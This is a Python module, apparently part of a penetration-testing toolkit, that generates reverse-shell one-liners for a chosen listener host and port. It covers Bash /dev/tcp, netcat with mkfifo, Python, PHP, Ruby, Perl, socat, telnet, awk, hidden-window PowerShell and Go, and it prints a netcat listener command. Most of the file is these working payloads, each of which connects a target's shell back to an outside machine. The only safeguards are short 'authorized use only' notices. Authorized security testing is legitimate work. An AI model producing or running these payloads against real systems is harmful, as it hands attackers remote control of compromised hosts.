"""Reverse shell payload generator (native, offline).

Generates ready-to-paste one-liner reverse shells for the most common
interpreters used in authorized penetration tests.
"""
from .base import safe_target


def available():
    return True


def _payloads(host, port):
    out = []
    out.append(("Bash (/dev/tcp)", f'bash -i >& /dev/tcp/{host}/{port} 0>&1'))
    out.append(("Bash (mkfifo)", f'mkfifo /tmp/.x; cat /tmp/.x | /bin/sh -i 2>&1 | nc {host} {port} > /tmp/.x; rm /tmp/.x'))
    out.append(("Python3", f'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''))
    out.append(("Python2", f'python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''))
    out.append(("Netcat (classic)", f'nc -e /bin/sh {host} {port}'))
    out.append(("Netcat (openbsd)", f'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f'))
    out.append(("PHP", f'php -r \'$sock=fsockopen("{host}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\''))
    out.append(("PHP (one-liner)", f'<?php $sock=fsockopen("{host}",{port});$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes); ?>'))
    out.append(("Ruby", f'ruby -rsocket -e\'f=TCPSocket.open("{host}",{port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\''))
    out.append(("Perl", f'perl -e \'use Socket;$i="{host}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};\''))
    out.append(("Socat", f'socat TCP:{host}:{port} EXEC:/bin/sh,pty,stderr,setsid,sigint,sane'))
    out.append(("Telnet", f'telnet {host} {port} | /bin/sh | telnet {host} {port}'))
    out.append(("Awk", f'awk \'BEGIN {{s = "/inet/tcp/{port}/{host}"; while(42) {{ do{{ printf "shell> " |& s; s |& getline c; if(c){{ while((c |& getline) > 0) print $0 |& s; close(c) }} }} while(c != "exit") close(s) }}}}\''))
    out.append(("PowerShell", f'powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient(\'{host}\',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \'PS \' + (pwd).Path + \'> \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"'))
    out.append(("Golang", f'echo \'package main;import"os/exec";import"net";func main(){{c,_:=net.Dial("tcp","{host}:{port}");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}} \' > /tmp/t.go && go run /tmp/t.go'))
    return out


def run(jid, job, tasks, params):
    host = safe_target(params.get("host", ""), r"[A-Za-z0-9.\-]")
    port = params.get("port", "4444")
    if not host:
        tasks.log(jid, "[!] Missing host (your listener IP or domain).\n")
        return
    tasks.log(jid, f"[*] Reverse shell payload generator (authorized tests only).\n")
    tasks.log(jid, f"[*] Listener host: {host}:{port}\n")
    tasks.log(jid, "[*] First start a listener on your attack box, e.g.:\n")
    tasks.log(jid, f'    nc -lvnp {port}\n')
    tasks.log(jid, "\n" + "=" * 64 + "\nPAYLOADS (pick the one that matches the target)\n" + "=" * 64 + "\n")
    for label, payload in _payloads(host, port):
        tasks.log(jid, f"\n--- {label} ---\n{payload}\n")
    tasks.log(jid, "\n[!] Authorized use only. Only run these on systems you own or have permission to test.\n")
    tasks.step(jid, "Payloads generated.")
